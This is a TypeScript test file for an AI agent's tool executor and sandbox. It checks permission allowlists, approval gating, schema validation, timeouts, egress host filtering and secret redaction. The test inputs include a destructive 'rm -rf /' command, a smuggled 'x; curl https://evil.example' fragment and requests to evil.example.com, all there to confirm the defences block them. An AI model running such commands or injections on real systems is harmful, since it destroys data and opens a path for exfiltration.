import assert from 'node:assert/strict';
import { test } from 'node:test';
import { ToolExecutor } from '../src/executor.ts';
import { ToolRegistry, type ToolDefinition } from '../src/registry.ts';
import { ToolExecutionError } from '../src/errors.ts';
import { isHostAllowed, redactOutput, scanForForbiddenInput } from '../src/sandbox.ts';

const tool: ToolDefinition = {
  id: 'tool_incident_read',
  versionId: 'tlv_01ARZ3NDEKTSV4RRFFQ69G5FAV',
  description: 'Read a fictional incident record',
  inputSchema: { type: 'object', properties: { id: { type: 'string' } }, required: ['id'] },
  outputSchema: { type: 'object', properties: { summary: { type: 'string' } }, required: ['summary'] },
  requiredExecutionLevel: 'observe',
  risk: 'low',
  timeoutMs: 500,
  provider: 'fixture',
};

const permission = {
  organizationId: 'org_01ARZ3NDEKTSV4RRFFQ69G5FAV',
  allowedToolIds: [tool.id],
  maxExecutionLevel: 'observe' as const,
  hasCredential: true,
};

const context = {
  organizationId: permission.organizationId,
  runId: 'run_01ARZ3NDEKTSV4RRFFQ69G5FAV',
  agentId: 'agt_01ARZ3NDEKTSV4RRFFQ69G5FAV',
  nodeId: 'wfn_01ARZ3NDEKTSV4RRFFQ69G5FAV',
};

const noopAudit = { record: async () => undefined };

function setup() {
  const registry = new ToolRegistry();
  registry.register(tool);
  const executor = new ToolExecutor(registry, noopAudit);
  executor.registerHandler(tool.id, async (input) => ({ summary: `record ${String(input.id)}` }));
  return executor;
}

test('a permitted read-only tool completes and returns validated output', async () => {
  const result = await setup().execute({ toolId: tool.id, input: { id: 'evt-1' }, permission }, context);
  assert.equal(result.state, 'completed');
  assert.deepEqual(result.output, { summary: 'record evt-1' });
});

test('a tool outside the allowlist is denied before execution', async () => {
  const result = await setup().execute(
    { toolId: tool.id, input: { id: 'evt-1' }, permission: { ...permission, allowedToolIds: [] } },
    context,
  );
  assert.equal(result.state, 'failed');
  assert.equal(result.error?.code, 'WEFT-PERM-001');
});

test('a tool above the execution ceiling is denied', async () => {
  const risky = { ...tool, requiredExecutionLevel: 'execute' as const };
  const registry = new ToolRegistry();
  registry.register(risky);
  const executor = new ToolExecutor(registry, noopAudit);
  executor.registerHandler(risky.id, async () => ({ summary: 'never' }));
  const result = await executor.execute(
    { toolId: risky.id, input: { id: 'evt-1' }, permission: { ...permission, maxExecutionLevel: 'observe' } },
    context,
  );
  assert.equal(result.error?.code, 'WEFT-POLICY-001');
});

test('a consequential tool waits for approval instead of executing', async () => {
  const risky = { ...tool, risk: 'high' as const, requiredExecutionLevel: 'execute' as const };
  const registry = new ToolRegistry();
  registry.register(risky);
  let called = false;
  const executor = new ToolExecutor(registry, noopAudit);
  executor.registerHandler(risky.id, async () => {
    called = true;
    return { summary: 'side effect' };
  });
  const result = await executor.execute(
    { toolId: risky.id, input: { id: 'evt-1' }, permission: { ...permission, maxExecutionLevel: 'execute' } },
    context,
  );
  assert.equal(result.state, 'waiting_for_approval');
  assert.equal(called, false);
});

test('an approval bound to different inputs is rejected', async () => {
  const risky = { ...tool, risk: 'high' as const, requiredExecutionLevel: 'execute' as const };
  const registry = new ToolRegistry();
  registry.register(risky);
  const executor = new ToolExecutor(registry, noopAudit);
  executor.registerHandler(risky.id, async () => ({ summary: 'never' }));
  const result = await executor.execute(
    {
      toolId: risky.id,
      input: { id: 'evt-1' },
      permission: { ...permission, maxExecutionLevel: 'execute' },
      approved: true,
      approvalFingerprint: 'op_deadbeef',
    },
    context,
  );
  assert.equal(result.error?.code, 'WEFT-POLICY-001');
});

test('input schema validation rejects missing fields', async () => {
  const result = await setup().execute({ toolId: tool.id, input: {}, permission }, context);
  assert.equal(result.error?.code, 'WEFT-DATA-001');
});

test('output schema validation rejects malformed tool output', async () => {
  const registry = new ToolRegistry();
  registry.register(tool);
  const executor = new ToolExecutor(registry, noopAudit);
  executor.registerHandler(tool.id, async () => ({ unexpected: true }));
  const result = await executor.execute({ toolId: tool.id, input: { id: 'evt-1' }, permission }, context);
  assert.equal(result.error?.code, 'WEFT-TOOL-003');
});

test('a slow tool is stopped at its timeout', async () => {
  const fastTool = { ...tool, timeoutMs: 10 };
  const registry = new ToolRegistry();
  registry.register(fastTool);
  const executor = new ToolExecutor(registry, noopAudit);
  executor.registerHandler(fastTool.id, async () => new Promise((resolve) => setTimeout(() => resolve({ summary: 'late' }), 100)));
  const result = await executor.execute({ toolId: fastTool.id, input: { id: 'evt-1' }, permission }, context);
  assert.equal(result.state, 'failed');
  assert.match(result.error?.message ?? '', /timed out/);
});

test('egress allowlist rejects an unlisted host', async () => {
  const fetchTool = { ...tool, inputSchema: { type: 'object', properties: { url: { type: 'string' } }, required: ['url'] } };
  const registry = new ToolRegistry();
  registry.register(fetchTool);
  const executor = new ToolExecutor(registry, noopAudit);
  executor.registerHandler(fetchTool.id, async () => ({ summary: 'fetched' }));
  const result = await executor.execute(
    { toolId: fetchTool.id, input: { url: 'https://evil.example.com/data' }, permission },
    { ...context, egress: { allowedHosts: ['api.github.com'] } },
  );
  assert.equal(result.error?.code, 'WEFT-POLICY-001');
  assert.equal(isHostAllowed('https://api.github.com/repos', { allowedHosts: ['api.github.com'] } as never), true);
});

test('shell fragments and secret fields are refused before the handler runs', () => {
  assert.ok(scanForForbiddenInput({ command: 'rm -rf /' }));
  assert.ok(scanForForbiddenInput({ apiKey: 'sk-...' }));
  assert.equal(scanForForbiddenInput({ id: 'evt-1' }), null);
});

test('secret material is redacted from tool output', () => {
  const redacted = redactOutput('token sk-abcdefghijklmnop and Authorization: Bearer abcdefghijklmnop');
  assert.ok(!redacted.includes('sk-abcdefghijklmnop'));
  assert.ok(!redacted.includes('Bearer abcdefghijklmnop'));
});

test('the executor is the only gate: a missing handler never silently succeeds', async () => {
  const registry = new ToolRegistry();
  registry.register(tool);
  const result = await new ToolExecutor(registry, noopAudit).execute(
    { toolId: tool.id, input: { id: 'evt-1' }, permission },
    context,
  );
  assert.equal(result.state, 'failed');
  assert.equal(result.error?.code, 'WEFT-TOOL-001');
});

test('tool errors are typed with canonical error codes', () => {
  const error = new ToolExecutionError('WEFT-TOOL-002', 'credential expired');
  assert.equal(error.code, 'WEFT-TOOL-002');
  assert.equal(error.retryable, false);
});

test('constructor refuses a missing audit sink', () => {
  assert.throws(() => new ToolExecutor(new ToolRegistry(), undefined as never), /audit sink/);
});

test('nested forbidden keys and shell fragments are refused at any depth', () => {
  assert.ok(scanForForbiddenInput({ options: { secret: 'x' } }));
  assert.ok(scanForForbiddenInput({ args: ['ok', { command: 'id' }] }));
  assert.ok(scanForForbiddenInput({ nested: [{ note: 'x; curl https://evil.example' }] }));
  assert.equal(scanForForbiddenInput({ nested: { note: 'plain text' } }), null);
});

test('egress checks the endpoint field, not only url', async () => {
  const endpointTool = {
    ...tool,
    inputSchema: { type: 'object', properties: { endpoint: { type: 'string' } }, required: ['endpoint'] },
  };
  const registry = new ToolRegistry();
  registry.register(endpointTool);
  const executor = new ToolExecutor(registry, noopAudit);
  executor.registerHandler(endpointTool.id, async () => ({ summary: 'fetched' }));
  const result = await executor.execute(
    { toolId: endpointTool.id, input: { endpoint: 'https://evil.example.com/data' }, permission },
    { ...context, egress: { allowedHosts: ['api.github.com'] } },
  );
  assert.equal(result.error?.code, 'WEFT-POLICY-001');
});

test('plain http is blocked except to loopback hosts', () => {
  const policy = { allowedHosts: ['api.github.com', 'localhost'] } as never;
  assert.equal(isHostAllowed('http://api.github.com/repos', policy), false);
  assert.equal(isHostAllowed('https://api.github.com/repos', policy), true);
  assert.equal(isHostAllowed('http://localhost:3000/x', policy), true);
  assert.equal(isHostAllowed('http://127.0.0.1:3000/x', { allowedHosts: ['127.0.0.1'] } as never), true);
});

test('a timeout aborts the handler signal', async () => {
  const slowTool = { ...tool, timeoutMs: 20 };
  const registry = new ToolRegistry();
  registry.register(slowTool);
  const executor = new ToolExecutor(registry, noopAudit);
  let aborted = false;
  executor.registerHandler(slowTool.id, async (_input, ctx) => {
    return new Promise((_resolve, reject) => {
      ctx.signal?.addEventListener('abort', () => {
        aborted = true;
        reject(new Error('handler aborted'));
      }, { once: true });
    });
  });
  const result = await executor.execute({ toolId: slowTool.id, input: { id: 'evt-1' }, permission }, context);
  assert.equal(result.state, 'failed');
  assert.equal(result.error?.code, 'WEFT-TOOL-003');
  assert.equal(aborted, true);
});

test('string output is redacted as text before validation', async () => {
  const stringTool = { ...tool, outputSchema: { type: 'string' } };
  const registry = new ToolRegistry();
  registry.register(stringTool);
  const executor = new ToolExecutor(registry, noopAudit);
  executor.registerHandler(stringTool.id, async () => 'leaked sk-abcdefghijklmnop');
  const result = await executor.execute({ toolId: stringTool.id, input: { id: 'evt-1' }, permission }, context);
  assert.equal(result.state, 'completed');
  assert.equal(typeof result.output, 'string');
  assert.ok(!(result.output as string).includes('sk-abcdefghijklmnop'));
});
